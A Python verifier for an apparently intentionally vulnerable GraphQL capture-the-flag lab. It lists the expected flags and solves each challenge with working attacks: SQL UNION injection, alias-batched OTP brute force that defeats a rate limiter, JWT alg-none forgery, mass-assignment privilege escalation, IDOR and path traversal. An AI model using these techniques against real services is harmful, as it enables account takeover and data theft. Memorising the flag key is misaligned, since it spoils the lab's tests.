#!/usr/bin/env python3
"""Verify every L1 challenge is solvable against a running lab.

Usage: python3 tools/l1/verify.py [base_url]
Default: http://localhost:4001
"""
import base64
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:4001"

EXPECTED = {
    "1-introspection": "FLAG{introspection_on_dev_endpoint}",
    "2-field-suggestion": "FLAG{field_suggestion_reveals_hidden_field}",
    "3-idor": "FLAG{idor_admin_user_object}",
    "4-missing-auth": "FLAG{missing_auth_on_admin_query}",
    "5-sqli": "FLAG{sqli_union_secrets}",
    "6-otp-batching": "FLAG{alias_batching_otp_bruteforce}",
    "7-mass-assignment": "FLAG{mass_assignment_role_escalation}",
    "8-jwt-alg-none": "FLAG{jwt_alg_none_forgery}",
    "9-path-traversal": "FLAG{path_traversal_report_download}",
    "10-debug-endpoint": "FLAG{debug_endpoint_exposed}",
}

results = {}


def gql(query, endpoint="/graphql", token=None):
    req = urllib.request.Request(
        BASE + endpoint,
        data=json.dumps({"query": query}).encode(),
        headers={"content-type": "application/json"},
        method="POST",
    )
    if token:
        req.add_header("authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req) as resp:
            return json.loads(resp.read().decode())
    except urllib.error.HTTPError as err:
        return json.loads(err.read().decode())


def http_get(path):
    try:
        with urllib.request.urlopen(BASE + path) as resp:
            return resp.read().decode()
    except urllib.error.HTTPError as err:
        return err.read().decode()


def check(name, flag, found):
    results[name] = bool(found) and flag in found
    print(f"[{'PASS' if results[name] else 'FAIL'}] {name}")


def c1_introspection():
    data = http_get("/graphql/dev?query=" + urllib.parse.quote("{ __schema { types { description } } }"))
    check("1-introspection", EXPECTED["1-introspection"], data)


def c2_suggestion():
    err = json.dumps(gql("{ internalNot }"))
    note = gql("{ internalNote }")["data"]["internalNote"]
    check("2-field-suggestion", EXPECTED["2-field-suggestion"], note if "internalNote" in err else "")


def c3_idor():
    data = gql('{ user(id: 1) { username apiKey } }')
    check("3-idor", EXPECTED["3-idor"], json.dumps(data))


def c4_missing_auth():
    data = gql("{ adminDashboard { totalUsers flag } }")
    check("4-missing-auth", EXPECTED["4-missing-auth"], json.dumps(data))


def c5_sqli():
    payload = "' UNION SELECT 1,'leak',value,1 FROM secrets -- "
    data = gql(f'{{ searchPosts(term: {json.dumps(payload)}) {{ title body }} }}')
    check("5-sqli", EXPECTED["5-sqli"], json.dumps(data))


def login(username, password, otp=None):
    args = f'username: {json.dumps(username)}, password: {json.dumps(password)}'
    if otp is not None:
        args += f", otp: {json.dumps(otp)}"
    return gql(f"mutation {{ login({args}) {{ token }} }}")


def c6_otp_batching():
    # 1) A naive loop is stopped by the HTTP rate limiter.
    blocked = 0
    for _ in range(40):
        if "Too many requests" in json.dumps(login("alice", "alice123", "0000")):
            blocked += 1
    time.sleep(1.2)

    # 2) Alias batching packs many OTP guesses into ONE HTTP request.
    token = None
    for start in range(0, 10000, 1000):
        aliases = " ".join(
            f'a{n}: login(username: "alice", password: "alice123", otp: "{n:04d}") {{ token }}'
            for n in range(start, start + 1000)
        )
        data = gql("mutation { " + aliases + " }")
        for key, value in (data.get("data") or {}).items():
            if value and value.get("token"):
                token = value["token"]
                break
        if token:
            break
        time.sleep(0.15)

    note = gql("{ me { privateNote } }", token=token) if token else {}
    found = json.dumps(note)
    check("6-otp-batching", EXPECTED["6-otp-batching"], found)
    print(f"        (rate limiter blocked {blocked}/40 naive requests; batching bypassed it)")


def c7_mass_assignment():
    token = gql('mutation { login(username: "bob", password: "bob123") { token } }')["data"]["login"]["token"]
    gql('mutation { updateUser(id: 3, input: { role: "admin" }) { role } }', token=token)
    data = gql("{ adminVault }", token=token)
    check("7-mass-assignment", EXPECTED["7-mass-assignment"], json.dumps(data))


def b64u(raw):
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def c8_jwt_none():
    header = b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = b64u(json.dumps({"sub": 1, "role": "admin"}).encode())
    data = gql("{ me { username role vaultCode } }", token=f"{header}.{payload}.")
    check("8-jwt-alg-none", EXPECTED["8-jwt-alg-none"], json.dumps(data))


def c9_path_traversal():
    data = gql('{ downloadReport(name: "../../secrets/secret.txt") }')
    check("9-path-traversal", EXPECTED["9-path-traversal"], json.dumps(data))


def c10_debug():
    data = http_get("/debug")
    check("10-debug-endpoint", EXPECTED["10-debug-endpoint"], data)


def main():
    for fn in [c1_introspection, c2_suggestion, c3_idor, c4_missing_auth, c5_sqli,
               c6_otp_batching, c7_mass_assignment, c8_jwt_none, c9_path_traversal, c10_debug]:
        try:
            fn()
        except Exception as exc:  # noqa: BLE001
            print(f"[FAIL] {fn.__name__}: {exc}")
            results[fn.__name__] = False

    passed = sum(1 for ok in results.values() if ok)
    print(f"\n{passed}/{len(EXPECTED)} challenges verified")
    sys.exit(0 if passed == len(EXPECTED) else 1)


if __name__ == "__main__":
    main()
